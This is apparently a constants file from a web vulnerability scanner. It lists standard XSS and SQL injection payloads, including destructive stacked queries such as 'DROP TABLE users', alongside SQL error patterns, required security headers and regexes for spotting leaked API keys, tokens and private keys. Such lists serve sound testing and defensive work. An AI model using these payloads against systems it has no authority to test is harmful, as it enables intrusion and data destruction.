export const XSS_PAYLOADS = [
  // Basic payloads
  '<script>alert(1)</script>',
  '<img src=x onerror=alert(1)>',
  '<svg onload=alert(1)>',
  
  // Evasion techniques
  '"><script>alert(1)</script>',
  "'><script>alert(1)</script>",
  '<script>alert(String.fromCharCode(88,83,83))</script>',
  
  // Event handlers
  '<body onload=alert(1)>',
  '<input onfocus=alert(1) autofocus>',
  '<select onfocus=alert(1) autofocus>',
  
  // HTML5 vectors
  '<details open ontoggle=alert(1)>',
  '<iframe srcdoc="<script>alert(1)</script>">',
  
  // Polyglot
  'javascript:alert(1)',
  'jaVasCript:/*-/*`/*\`/*\'/*"/**/(/* */onerror=alert(1) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert(1)//',
];

export const SQL_INJECTION_PAYLOADS = [
  // Authentication bypass
  "' OR '1'='1",
  "' OR '1'='1' --",
  "' OR '1'='1' /*",
  "admin' --",
  "admin' #",
  "admin'/*",
  
  // UNION-based
  "' UNION SELECT NULL--",
  "' UNION SELECT NULL,NULL--",
  "' UNION SELECT NULL,NULL,NULL--",
  
  // Error-based
  "' AND 1=CONVERT(int, (SELECT @@version))--",
  "' AND 1=1--",
  "' AND 1=2--",
  
  // Time-based blind
  "' AND SLEEP(5)--",
  "' WAITFOR DELAY '0:0:5'--",
  "'; WAITFOR DELAY '0:0:5'--",
  
  // Boolean-based blind
  "' AND '1'='1",
  "' AND '1'='2",
  
  // Stacked queries
  "'; DROP TABLE users--",
  "'; DELETE FROM users WHERE '1'='1",
];

export const SQL_ERROR_PATTERNS = [
  'SQL syntax',
  'mysql_fetch',
  'mysql_num_rows',
  'ORA-',
  'PostgreSQL',
  'SQLite',
  'Microsoft SQL',
  'ODBC',
  'SQLException',
  'Warning: pg_',
  'valid MySQL result',
  'MySqlClient',
  'com.mysql.jdbc',
  'org.postgresql',
  'Unclosed quotation mark',
];

export const REQUIRED_SECURITY_HEADERS = [
  'Content-Security-Policy',
  'X-Frame-Options',
  'X-Content-Type-Options',
  'Strict-Transport-Security',
  'X-XSS-Protection',
  'Referrer-Policy',
  'Permissions-Policy',
];

export const SECRET_PATTERNS = [
  // API Keys
  { pattern: /api[_-]?key[_-]?=["']?([a-zA-Z0-9_\-]{20,})["']?/gi, type: 'API Key' },
  { pattern: /apikey["']?\s*[:=]\s*["']?([a-zA-Z0-9_\-]{20,})["']?/gi, type: 'API Key' },
  
  // AWS
  { pattern: /AKIA[0-9A-Z]{16}/g, type: 'AWS Access Key' },
  { pattern: /aws[_-]?secret[_-]?access[_-]?key["']?\s*[:=]\s*["']?([a-zA-Z0-9/+=]{40})["']?/gi, type: 'AWS Secret Key' },
  
  // Google
  { pattern: /AIza[0-9A-Za-z\-_]{35}/g, type: 'Google API Key' },
  
  // GitHub
  { pattern: /ghp_[a-zA-Z0-9]{36}/g, type: 'GitHub Token' },
  { pattern: /github_pat_[a-zA-Z0-9]{22}_[a-zA-Z0-9]{59}/g, type: 'GitHub PAT' },
  
  // Generic secrets
  { pattern: /secret["']?\s*[:=]\s*["']?([a-zA-Z0-9_\-]{20,})["']?/gi, type: 'Generic Secret' },
  { pattern: /password["']?\s*[:=]\s*["']?([^"'\s]{8,})["']?/gi, type: 'Hardcoded Password' },
  { pattern: /token["']?\s*[:=]\s*["']?([a-zA-Z0-9_\-]{20,})["']?/gi, type: 'Token' },
  
  // Private keys
  { pattern: /-----BEGIN (RSA |DSA )?PRIVATE KEY-----/g, type: 'Private Key' },
];

